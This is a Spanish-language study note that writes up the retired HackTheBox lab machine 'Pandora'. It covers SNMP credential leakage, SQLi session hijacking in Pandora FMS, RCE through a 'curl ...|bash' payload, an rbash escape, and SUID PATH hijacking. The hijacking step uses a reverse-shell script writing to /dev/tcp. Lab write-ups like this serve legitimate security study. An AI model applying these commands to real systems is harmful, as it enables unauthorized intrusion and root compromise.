---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Pandora"
formato: máquina
leido: 
aliases:
  - HTB Pandora
  - Pandora
tags:
  - dominio/web
  - plataforma/linux
---

# @htb-pandora

## De qué va

Máquina **Pandora** de HackTheBox (Linux, Media, retirada). Cadena **web → root**: **SNMP** filtra creds SSH, un Pandora FMS en `localhost` cae por **SQLi de robo de sesión** y RCE, y el privesc es un **SUID con PATH hijacking** sobre `tar`.

## Cadena en una línea

escaneo **UDP** → **161 (SNMP)** community `public` filtra `daniel:HotelBabylon23` → `ssh daniel` → Apache interno expone **Pandora FMS 7.0NG.742** solo en `localhost` → port forward SSH → **SQLi** en `chart_generator.php?session_id=` roba la sesión de `matt` → RCE por *Events*/*File Manager* → `matt` → escape de **rbash** (`at`, GTFOBins) → SUID `/usr/bin/pandora_backup` llama `tar` por ruta relativa → **PATH hijacking** → `root`.

## Foothold — SNMP → SSH → Pandora FMS SQLi/RCE

> **Técnica:** [[SNMP - matriz de referencia]] · [[Escaneo - sondeo de puertos UDP]] · [[MOC - SQL injection]] · [[Reenvío de puertos local y remoto]]
>
> 1. UDP → **SNMP**; `snmpbulkwalk -v1 -c public` filtra `daniel:HotelBabylon23` (de un script de monitoreo). `ssh daniel`.
> 2. `/etc/apache2/sites-enabled/pandora.conf` revela **Pandora FMS 7.0NG.742** solo en `localhost`. `ssh -L 80:localhost:80` (o `-D 9090` + proxychains).
> 3. **SQLi** auth-bypass en `chart_generator.php` (parámetro `session_id`): robo la cookie de `matt` o inyecto `id_usuario|s:5:"admin"`. Ya autenticado, RCE por *Events* (payload `curl ...|bash`) o subiendo `.php` en *File Manager*.
> 4. **Confirma:** shell `matt`; `user.txt`.

^foothold

## Root — escape rbash + SUID PATH hijacking

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] (SUID) · [[Escape de shell restringida]]
>
> 1. `matt` cae en **rbash**: el SUID `pandora_backup` falla por permisos. Escapo con `echo "/bin/sh <$(tty) >$(tty) 2>$(tty)" | at now` (o dejo mi clave en `authorized_keys` y reentro).
> 2. `find / -perm -4000` → `/usr/bin/pandora_backup`. `strings` confirma que llama `tar` por **ruta relativa**.
> 3. **PATH hijacking:**
>    ```bash
>    echo -e '#!/bin/bash\nbash -i >& /dev/tcp/10.10.14.x/4444 0>&1' > /tmp/tar
>    chmod +x /tmp/tar; export PATH=/tmp:$PATH
>    /usr/bin/pandora_backup
>    ```
> 4. **Confirma:** shell `root` en el listener; `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[SNMP - matriz de referencia]] · [[Enumeración de privesc Linux - matriz de referencia]] · [[Escape de shell restringida]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-pandora`)
- [ ] Candidato a fila de matriz (`[[SNMP - matriz de referencia]]`): **SNMP como fuente de credenciales** (comparte con [[@htb-monitored]]).
- [ ] Candidato a zettel: **SUID que llama binario por ruta relativa → PATH hijacking** (recurre con [[@htb-magic]]). Enlace naranja arriba.

## Notas

Patrón clásico de Media: **SNMP para entrar, app interna para el user, SUID para root**. El robo de sesión por SQLi evita crackear nada — inyectás un `id_usuario` serializado y sos admin. El PATH hijacking es el privesc SUID más repetido del set; la vuelta extra acá es el escape de rbash antes de poder usarlo.
